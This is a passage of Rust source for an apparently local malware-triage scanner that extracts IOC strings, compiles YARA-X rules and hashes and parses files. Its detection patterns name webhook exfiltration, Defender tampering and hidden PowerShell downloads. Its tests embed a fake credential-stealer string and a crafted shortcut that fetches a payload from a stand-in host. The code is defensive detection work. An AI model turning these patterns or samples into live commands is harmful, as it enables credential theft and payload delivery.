        target_path,
        relative_path,
        arguments: arguments.map(|a| a.trim().to_string()).filter(|a| !a.is_empty()),
        working_dir: working_dir.filter(|w| !w.trim().is_empty()),
        icon_location: icon_location.filter(|i| !i.trim().is_empty()),
        show_command,
        suspicious_indicators,
    })
}

fn is_public_ipv4(ip: &str) -> bool {
    let parts: Vec<u8> = ip.split('.').filter_map(|p| p.parse::<u8>().ok()).collect();
    if parts.len() != 4 {
        return false;
    }
    let (a, b, c, d) = (parts[0], parts[1], parts[2], parts[3]);
    if a == 0 || a == 10 || a == 127 || a >= 224 {
        return false;
    }
    if a == 169 && b == 254 {
        return false;
    }
    if a == 172 && (16..=31).contains(&b) {
        return false;
    }
    if a == 192 && b == 168 {
        return false;
    }
    if a == 100 && (64..=127).contains(&b) {
        return false;
    }
    if (b == 0 && c == 0) || (a <= 10 && d == 0) {
        return false;
    }
    true
}

fn extract_ioc_strings(filepath: &Path, size_bytes: u64) -> IocStrings {
    const MAX_CHUNK: usize = 16 * 1024 * 1024;
    let mut chunks: Vec<Vec<u8>> = Vec::new();
    let mut truncated = false;

    if let Ok(mut f) = File::open(filepath) {
        if size_bytes <= (MAX_CHUNK as u64) * 2 {
            let mut buf = Vec::with_capacity(size_bytes as usize);
            let _ = f.read_to_end(&mut buf);
            chunks.push(buf);
        } else {
            truncated = true;
            let mut head = vec![0u8; MAX_CHUNK];
            if let Ok(n) = f.read(&mut head) {
                head.truncate(n);
                chunks.push(head);
            }
            if f.seek(SeekFrom::Start(size_bytes - MAX_CHUNK as u64)).is_ok() {
                let mut tail = vec![0u8; MAX_CHUNK];
                if let Ok(n) = f.read(&mut tail) {
                    tail.truncate(n);
                    chunks.push(tail);
                }
            }
        }
    }

    const BENIGN_DOMAINS: &[&str] = &[
        "schemas.microsoft.com",
        "w3.org",
        "crl.microsoft.com",
        "ocsp.",
        "crl.",
        "cacerts.",
        "certs.",
        "timestamp.",
        "ts-crl.",
        "ts-aia.",
        "ts-ocsp.",
        "digicert.com",
        "verisign.com",
        "symcb.com",
        "symcd.com",
        "sectigo.com",
        "comodoca.com",
        "globalsign.com",
        "thawte.com",
        "entrust.net",
        "usertrust.com",
        "xmlsoap.org",
        "purl.org",
        "creativecommons.org",
        "www.gnu.org",
        "opensource.org",
        "schemas.openxmlformats.org",
        "ns.adobe.com",
        "microsoft.com/pki",
    ];

    let url_re = Regex::new(r"https?://[A-Za-z0-9\-._~:/?#\[\]@!$&'()*+,;=%]{5,200}").unwrap();
    let ip_re = Regex::new(
        r"(?:^|[^0-9.])((?:(?:25[0-5]|2[0-4][0-9]|1[0-9]{2}|[1-9]?[0-9])\.){3}(?:25[0-5]|2[0-4][0-9]|1[0-9]{2}|[1-9]?[0-9]))(?:[^0-9.]|$)",
    )
    .unwrap();

    let patterns: Vec<(&str, &str, Regex)> = vec![
        ("discord_webhook", "critical", Regex::new(r"(?i)https?://(?:canary\.|ptb\.)?discord(?:app)?\.com/api/webhooks/[^\s\x22'<>]{10,}").unwrap()),
        ("telegram_bot_api", "critical", Regex::new(r"(?i)https?://api\.telegram\.org/bot[0-9A-Za-z:_\-]{10,}").unwrap()),
        ("defender_exclusion", "critical", Regex::new(r"(?i)(?:Add|Set)-MpPreference[^\r\n]{0,120}").unwrap()),
        ("shadow_copy_delete", "critical", Regex::new(r"(?i)vssadmin(?:\.exe)?\s+delete\s+shadows|wmic\s+shadowcopy\s+delete").unwrap()),
        ("powershell_obfuscated", "high", Regex::new(r"(?i)powershell(?:\.exe)?[^\r\n]{0,120}(?:-enc|-encodedcommand|-w\s+hidden|-windowstyle\s+hidden|downloadstring|iex\b)").unwrap()),
        ("lolbin_download", "high", Regex::new(r"(?i)(?:certutil(?:\.exe)?\s+-urlcache|mshta(?:\.exe)?\s+https?://|bitsadmin(?:\.exe)?\s+/transfer)").unwrap()),
        ("schtasks_create", "high", Regex::new(r"(?i)schtasks(?:\.exe)?\s+/create[^\r\n]{0,120}").unwrap()),
        ("stratum_miner", "high", Regex::new(r"(?i)stratum\+(?:tcp|ssl)://[^\s\x22'<>]{5,120}").unwrap()),
        ("paste_or_temp_host", "medium", Regex::new(r"(?i)https?://(?:pastebin\.com|raw\.githubusercontent\.com|transfer\.sh|gofile\.io|anonfiles\.com|catbox\.moe|discord\.com/attachments)/[^\s\x22'<>]{5,160}").unwrap()),
    ];

    let mut urls = BTreeSet::new();
    let mut ips = BTreeSet::new();
    let mut hits = Vec::new();
    let mut seen_hits = BTreeSet::new();

    for chunk in &chunks {
        // Also collapse UTF-16LE ASCII pairs into ASCII for wide-string detection
        let mut wide = Vec::with_capacity(chunk.len() / 2);
        let mut i = 0;
        while i + 1 < chunk.len() {
            if (0x20..=0x7E).contains(&chunk[i]) && chunk[i + 1] == 0 {
                wide.push(chunk[i]);
                i += 2;
            } else {
                wide.push(b' ');
                i += 1;
            }
        }

        for buf in [chunk.as_slice(), wide.as_slice()] {
            for m in url_re.find_iter(buf) {
                if urls.len() >= 60 {
                    break;
                }
                let u = String::from_utf8_lossy(m.as_bytes())
                    .trim_end_matches(&['.', ',', ')', ';', ':', '"', '\''][..])
                    .to_string();
                let low = u.to_lowercase();
                if !BENIGN_DOMAINS.iter().any(|d| low.contains(d)) {
                    urls.insert(u);
                }
            }

            for cap in ip_re.captures_iter(buf) {
                if ips.len() >= 40 {
                    break;
                }
                if let Some(m) = cap.get(1) {
                    let ip = String::from_utf8_lossy(m.as_bytes()).to_string();
                    if is_public_ipv4(&ip) {
                        ips.insert(ip);
                    }
                }
            }

            for (name, sev, re) in &patterns {
                for m in re.find_iter(buf) {
                    if hits.len() >= 30 {
                        break;
                    }
                    let ev: String = String::from_utf8_lossy(m.as_bytes())
                        .trim()
                        .chars()
                        .take(160)
                        .collect();
                    let key = ((*name).to_string(), ev.to_lowercase());
                    if seen_hits.insert(key) {
                        hits.push(StringRedFlag {
                            indicator: (*name).to_string(),
                            severity: (*sev).to_string(),
                            evidence: ev,
                        });
                    }
                }
            }
        }
    }

    IocStrings {
        scanned_partially: truncated,
        external_urls: urls.into_iter().take(150).collect(),
        external_ips: ips.into_iter().take(100).collect(),
        suspicious_string_hits: hits,
    }
}

struct CachedYaraRules {
    fingerprint: String,
    rules: yara_x::Rules,
    rule_files: Vec<String>,
    loaded_rule_count: usize,
    errors: Vec<String>,
}

static YARA_RULES_CACHE: OnceLock<Mutex<HashMap<PathBuf, Arc<CachedYaraRules>>>> = OnceLock::new();

/// Split a large multi-rule YARA bundle into (import_header, Vec<rule_block>).
fn split_yara_source(src: &str) -> (String, Vec<String>) {
    let mut imports = Vec::new();
    let mut blocks: Vec<String> = Vec::new();
    let mut current = String::new();
    let mut in_rule = false;

    for line in src.lines() {
        let trimmed = line.trim_start();
        if !in_rule && trimmed.starts_with("import ") {
            imports.push(line.to_string());
            continue;
        }
        let starts_rule = trimmed.starts_with("rule ")
            || trimmed.starts_with("private rule ")
            || trimmed.starts_with("global rule ")
            || trimmed.starts_with("global private rule ")
            || trimmed.starts_with("private global rule ");
        if starts_rule && !trimmed.starts_with("//") && !trimmed.starts_with('*') {
            if in_rule && !current.trim().is_empty() {
                blocks.push(std::mem::take(&mut current));
            }
            in_rule = true;
            current.push_str(line);
            current.push('\n');
        } else if in_rule {
            current.push_str(line);
            current.push('\n');
        }
    }
    if in_rule && !current.trim().is_empty() {
        blocks.push(current);
    }
    (imports.join("\n"), blocks)
}

fn compile_yara_file_resilient(
    compiler: &mut yara_x::Compiler,
    fname: &str,
    src: &str,
    errors: &mut Vec<String>,
) -> usize {
    let (imports, blocks) = split_yara_source(src);
    let total_blocks = blocks.len().max(1);

    // Fast path: test adding entire file to a scratch compiler first so a single bad rule never corrupts `compiler`
    let mut test_c = yara_x::Compiler::new();
    test_c.relaxed_re_syntax(true);
    if test_c.add_source(src).is_ok() {
        if compiler.add_source(src).is_ok() {
            return total_blocks;
        }
    }

    // Resilient chunked fallback: test chunks of 64 rules; only dissect failing chunks 1-by-1
    let mut loaded = 0usize;
    let mut skipped = 0usize;
    for chunk in blocks.chunks(64) {
        let mut combined = String::with_capacity(imports.len() + 16384);
        if !imports.is_empty() {
            combined.push_str(&imports);
            combined.push('\n');
        }
        for b in chunk {
            combined.push_str(b);
            combined.push('\n');
        }

        let mut tc = yara_x::Compiler::new();
        tc.relaxed_re_syntax(true);
        if tc.add_source(combined.as_str()).is_ok() && compiler.add_source(combined.as_str()).is_ok() {
            loaded += chunk.len();
            continue;
        }

        for b in chunk {
            let mut single = String::with_capacity(imports.len() + b.len() + 4);
            if !imports.is_empty() {
                single.push_str(&imports);
                single.push('\n');
            }
            single.push_str(b);
            let mut sc = yara_x::Compiler::new();
            sc.relaxed_re_syntax(true);
            if sc.add_source(single.as_str()).is_ok() && compiler.add_source(single.as_str()).is_ok() {
                loaded += 1;
            } else {
                skipped += 1;
            }
        }
    }

    if skipped > 0 {
        errors.push(format!(
            "{fname}: loaded {loaded} rules ({skipped} legacy rules skipped for yara-x compatibility)"
        ));
    }
    loaded
}

fn get_or_compile_yara_rules(rules_dir: &Path) -> Option<Arc<CachedYaraRules>> {
    let mut rule_paths = Vec::new();
    if let Ok(rd) = fs::read_dir(rules_dir) {
        for entry in rd.flatten() {
            let p = entry.path();
            if p.is_file() {
                if let Some(ext) = p.extension().and_then(|e| e.to_str()) {
                    if ext.eq_ignore_ascii_case("yar") || ext.eq_ignore_ascii_case("yara") {
                        rule_paths.push(p);
                    }
                }
            }
        }
    }
    rule_paths.sort();
    if rule_paths.is_empty() {
        return None;
    }

    // Build a fast fingerprint from filenames + sizes so adding/editing a rule file refreshes the cache automatically
    let mut fp_parts = Vec::new();
    for rp in &rule_paths {
        let len = fs::metadata(rp).map(|m| m.len()).unwrap_or(0);
        let nm = rp.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
        fp_parts.push(format!("{nm}:{len}"));
    }
    let fingerprint = fp_parts.join("|");
    let dir_key = rules_dir.to_path_buf();

    let cache = YARA_RULES_CACHE.get_or_init(|| Mutex::new(HashMap::new()));
    if let Ok(guard) = cache.lock() {
        if let Some(existing) = guard.get(&dir_key) {
            if existing.fingerprint == fingerprint {
                return Some(existing.clone());
            }
        }
    }

    let mut compiler = yara_x::Compiler::new();
    compiler.relaxed_re_syntax(true);
    let mut loaded_files = Vec::new();
    let mut errors = Vec::new();
    let mut total_rules = 0usize;

    for rp in &rule_paths {
        let fname = rp
            .file_name()
            .map(|n| n.to_string_lossy().to_string())
            .unwrap_or_default();
        match fs::read_to_string(rp) {
            Ok(src) => {
                let count = compile_yara_file_resilient(&mut compiler, &fname, &src, &mut errors);
                if count > 0 {
                    total_rules += count;
                    loaded_files.push(format!("{fname} ({count})"));
                } else {
                    errors.push(format!("{fname}: 0 compatible rules compiled"));
                }
            }
            Err(e) => errors.push(format!("{fname}: {e}")),
        }
    }

    if loaded_files.is_empty() {
        return None;
    }

    let bundle = Arc::new(CachedYaraRules {
        fingerprint,
        rules: compiler.build(),
        rule_files: loaded_files,
        loaded_rule_count: total_rules,
        errors,
    });

    if let Ok(mut guard) = cache.lock() {
        guard.insert(dir_key, bundle.clone());
    }
    Some(bundle)
}

pub fn run_yarax_scan(filepath: &Path, rules_dir: &Path, size_bytes: u64) -> YaraScanReport {
    let Some(bundle) = get_or_compile_yara_rules(rules_dir) else {
        return YaraScanReport {
            engine: "yara-x (native Rust)".into(),
            available: true,
            rule_files: vec![],
            loaded_rule_count: 0,
            matches: vec![],
            errors: vec![],
        };
    };

    let mut errors = bundle.errors.clone();
    let mut scanner = yara_x::Scanner::new(&bundle.rules);
    scanner.set_timeout(std::time::Duration::from_secs(20));

    // Read file or first 32MB for huge files
    let scan_bytes_res = if size_bytes <= 250 * 1024 * 1024 {
        fs::read(filepath)
    } else {
        File::open(filepath).and_then(|mut f| {
            let mut buf = vec![0u8; 32 * 1024 * 1024];
            let n = f.read(&mut buf)?;
            buf.truncate(n);
            Ok(buf)
        })
    };

    let mut matches = Vec::new();
    match scan_bytes_res {
        Ok(data) => match scanner.scan(&data) {
            Ok(results) => {
                for rule in results.matching_rules() {
                    let mut category = String::new();
                    let mut severity = String::new();
                    let mut description = String::new();
                    let mut score: Option<i64> = None;

                    for (k, v) in rule.metadata() {
                        match (k, v) {
                            ("score", yara_x::MetaValue::Integer(i)) => {
                                score = Some(i);
                            }
                            (key, val) => {
                                let s = match val {
                                    yara_x::MetaValue::String(s) => s.to_string(),
                                    yara_x::MetaValue::Integer(i) => i.to_string(),
                                    yara_x::MetaValue::Float(f) => f.to_string(),
                                    yara_x::MetaValue::Bool(b) => b.to_string(),
                                    yara_x::MetaValue::Bytes(b) => {
                                        String::from_utf8_lossy(b).to_string()
                                    }
                                };
                                match key {
                                    "category" => category = s,
                                    "severity" => severity = s,
                                    "description" => description = s,
                                    _ => {}
                                }
                            }
                        }
                    }

                    if category.is_empty() {
                        let id_low = rule.identifier().to_lowercase();
                        category = if id_low.contains("hacktool") || id_low.contains("crack") || id_low.contains("pua") {
                            "crack_or_hacktool".to_string()
                        } else {
                            "yara_forge_malware".to_string()
                        };
                    }
                    if severity.is_empty() {
                        severity = match score {
                            Some(s) if s >= 85 => "critical".to_string(),
                            Some(s) if s >= 75 => "high".to_string(),
                            Some(s) if s >= 65 => "medium".to_string(),
                            _ => "info".to_string(),
                        };
                    }

                    let matched_patterns: Vec<String> = rule
                        .patterns()
                        .filter(|p| p.matches().len() > 0)
                        .map(|p| p.identifier().to_string())
                        .take(12)
                        .collect();

                    matches.push(YaraMatch {
                        rule: rule.identifier().to_string(),
                        category,
                        severity,
                        description,
                        matched_patterns,
                    });
                }
            }
            Err(e) => errors.push(format!("YARA-X scan error: {e}")),
        },
        Err(e) => errors.push(format!("File read error: {e}")),
    }

    YaraScanReport {
        engine: format!("yara-x (native Rust, {} rules)", bundle.loaded_rule_count),
        available: true,
        rule_files: bundle.rule_files.clone(),
        loaded_rule_count: bundle.loaded_rule_count,
        matches,
        errors,
    }
}

pub fn run_local_static_analysis(filepath: &Path, rules_dir: &Path) -> Result<LocalStaticReport> {
    run_local_static_analysis_opts(filepath, rules_dir, true)
}

pub fn run_local_static_analysis_opts(
    filepath: &Path,
    rules_dir: &Path,
    deep_pe_yarax: bool,
) -> Result<LocalStaticReport> {
    run_local_static_analysis_controlled(filepath, rules_dir, deep_pe_yarax, || Ok(deep_pe_yarax))
        .map(|(report, _)| report)
}

pub fn run_local_static_analysis_controlled(
    filepath: &Path,
    rules_dir: &Path,
    deep_pe_yarax: bool,
    checkpoint: impl Fn() -> Result<bool>,
) -> Result<(LocalStaticReport, bool)> {
    let mut file = File::open(filepath)
        .with_context(|| format!("Unable to open file {}", filepath.display()))?;

    let mut sha256_h = Sha256::new();
    let mut sha1_h = Sha1::new();
    let mut md5_h = Md5::new();
    let mut counts = [0u64; 256];
    let mut total_size: u64 = 0;
    let mut magic_bytes = Vec::new();
    let mut buf = vec![0u8; 1024 * 1024];

    loop {
        // The hash is still needed if the user skips deeper local analysis.
        checkpoint()?;
        let n = file.read(&mut buf)?;
        if n == 0 {
            break;
        }
        let slice = &buf[..n];
        if magic_bytes.is_empty() {
            magic_bytes.extend_from_slice(&slice[..n.min(32)]);
        }
        sha256_h.update(slice);
        sha1_h.update(slice);
        md5_h.update(slice);
        for &b in slice {
            counts[b as usize] += 1;
        }
        total_size += n as u64;
    }

    let file_name = filepath
        .file_name()
        .map(|n| n.to_string_lossy().to_string())
        .unwrap_or_else(|| "unknown".into());
    let ext = filepath
        .extension()
        .map(|e| format!(".{}", e.to_string_lossy().to_lowercase()))
        .unwrap_or_default();
    let abs_path = fs::canonicalize(filepath)
        .unwrap_or_else(|_| filepath.to_path_buf())
        .display()
        .to_string()
        .trim_start_matches(r"\\?\")
        .to_string();

    let overall_entropy = entropy_from_counts(&counts, total_size);
    let magic_hex = hex::encode_upper(&magic_bytes[..magic_bytes.len().min(16)]);
    let detected_format = detect_format(&magic_bytes, &ext);

    let analyze = || -> Result<Option<_>> {
        if !checkpoint()? {
            return Ok(None);
        }
        let pe = analyze_pe(filepath, total_size);
        if !checkpoint()? {
            return Ok(None);
        }
        let archive = analyze_archive(filepath, &magic_bytes, &ext);
        if !checkpoint()? {
            return Ok(None);
        }
        let lnk = analyze_lnk(filepath, &magic_bytes, &ext);
        if !checkpoint()? {
            return Ok(None);
        }
        let signature = check_authenticode_signature(filepath);
        if !checkpoint()? {
            return Ok(None);
        }
        let iocs = extract_ioc_strings(filepath, total_size);
        if !checkpoint()? {
            return Ok(None);
        }
        let yara = run_yarax_scan(filepath, rules_dir, total_size);
        Ok(checkpoint()?.then_some((pe, archive, lnk, signature, iocs, yara)))
    };
    let analysis = if deep_pe_yarax { analyze()? } else { None };
    let analyzed = analysis.is_some();
    let (pe_analysis, archive_analysis, lnk_analysis, authenticode, ioc_strings, yarax) = analysis.unwrap_or_else(|| {
        (
            None,
            None,
            None,
            json!({"Status": if deep_pe_yarax { "Skipped by user" } else { "Skipped (Local PE & YARA-X disabled)" }}),
            IocStrings {
                scanned_partially: false,
                external_urls: vec![],
                external_ips: vec![],
                suspicious_string_hits: vec![],
            },
            YaraScanReport {
                engine: "yara-x (skipped)".into(),
                available: false,
                rule_files: vec![],
                loaded_rule_count: 0,
                matches: vec![],
                errors: vec![],
            },
        )
    });

    let report = LocalStaticReport {
        file_name,
        file_path: abs_path,
        extension: ext,
        sha256: hex::encode(sha256_h.finalize()),
        sha1: hex::encode(sha1_h.finalize()),
        md5: hex::encode(md5_h.finalize()),
        size_bytes: total_size,
        size_human: format_size(total_size),
        magic_hex,
        detected_format,
        overall_entropy,
        authenticode,
        pe_analysis,
        archive_analysis,
        lnk_analysis,
        ioc_strings,
        yarax,
    };
    Ok((report, analyzed))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn skipped_local_analysis_still_hashes_the_file() {
        let project = Path::new(env!("CARGO_MANIFEST_DIR"));
        let filepath = project.join("Cargo.toml");
        let (report, analyzed) =
            run_local_static_analysis_controlled(&filepath, &project.join("rules"), true, || Ok(false))
                .unwrap();
        assert!(!analyzed);
        assert_eq!(report.authenticode["Status"], "Skipped by user");
        assert_eq!(report.sha256, hex::encode(Sha256::digest(fs::read(filepath).unwrap())));
    }

    #[test]
    fn test_yarax_crack_vs_trojan() {
        let rules_path = Path::new("rules/threat_and_crack.yar");
        if !rules_path.is_file() {
            return;
        }
        let src = fs::read_to_string(rules_path).unwrap();
        let mut compiler = yara_x::Compiler::new();
        compiler.add_source(src.as_str()).unwrap();
        let rules = compiler.build();
        let mut scanner = yara_x::Scanner::new(&rules);

        let benign_crack = b"Goldberg steam_emu.ini steam_settings UPX0 UPX1";
        let hits: Vec<String> = scanner
            .scan(benign_crack)
            .unwrap()
            .matching_rules()
            .map(|r| r.identifier().to_string())
            .collect();
        assert!(hits.contains(&"Context_Crack_Or_SteamEmu_Markers".to_string()));
        assert!(!hits.iter().any(|h| h.starts_with("NonCrack_")));

        let trojan = b"Goldberg steam_emu.ini Google\\Chrome\\User Data Login Data Local State https://discord.com/api/webhooks/1234567890/abc Add-MpPreference -ExclusionPath C:\\";
        let trojan_hits: Vec<String> = scanner
            .scan(trojan)
            .unwrap()
            .matching_rules()
            .map(|r| r.identifier().to_string())
            .collect();
        assert!(trojan_hits.contains(&"NonCrack_Browser_Credential_Theft".to_string()));
        assert!(trojan_hits.contains(&"NonCrack_Discord_Or_Telegram_Exfiltration".to_string()));
        assert!(trojan_hits.contains(&"NonCrack_Defender_Tampering_Or_Ransom_Prep".to_string()));
    }

    #[test]
    fn test_yara_forge_bundle_compiles() {
        let rules_dir = Path::new("rules");
        if !rules_dir.join("yara-forge-core.yar").is_file() {
            return;
        }
        let bundle = get_or_compile_yara_rules(rules_dir).expect("YARA-Forge bundle should compile");
        assert!(
            bundle.loaded_rule_count >= 4000,
            "Expected >= 4000 YARA-Forge rules compiled, got {}",
            bundle.loaded_rule_count
        );
    }

    #[test]
    fn test_lnk_parser_flags_hidden_powershell() {
        // Synthesize a minimal valid MS-SHLLINK (.lnk) with HasArguments + IsUnicode + SW_SHOWMINNOACTIVE
        let mut buf = vec![0u8; 76];
        buf[0..8].copy_from_slice(&[0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00]);
        let flags: u32 = 0x20 | 0x80; // HasArguments | IsUnicode
        buf[20..24].copy_from_slice(&flags.to_le_bytes());
        let show_cmd: u32 = 7; // SW_SHOWMINNOACTIVE
        buf[60..64].copy_from_slice(&show_cmd.to_le_bytes());

        let args = "   powershell -w hidden -enc SQBFAFgA https://evil.example/payload.ps1";
        let u16s: Vec<u16> = args.encode_utf16().collect();
        buf.extend_from_slice(&(u16s.len() as u16).to_le_bytes());
        for w in u16s {
            buf.extend_from_slice(&w.to_le_bytes());
        }

        let tmp = std::env::temp_dir().join("vt_test_trap.lnk");
        fs::write(&tmp, &buf).unwrap();
        let parsed = analyze_lnk(&tmp, &buf[..8], ".lnk").expect("Should parse LNK");
        let _ = fs::remove_file(&tmp);

        assert!(parsed.show_command.contains("SW_SHOWMINNOACTIVE"));
        assert!(parsed.arguments.as_deref().unwrap_or("").contains("powershell"));
        assert!(parsed.suspicious_indicators.iter().any(|i| i.contains("PowerShell")));
        assert!(parsed.suspicious_indicators.iter().any(|i| i.contains("Base64")));
        assert!(parsed.suspicious_indicators.iter().any(|i| i.contains("HTTPS")));
    }
}
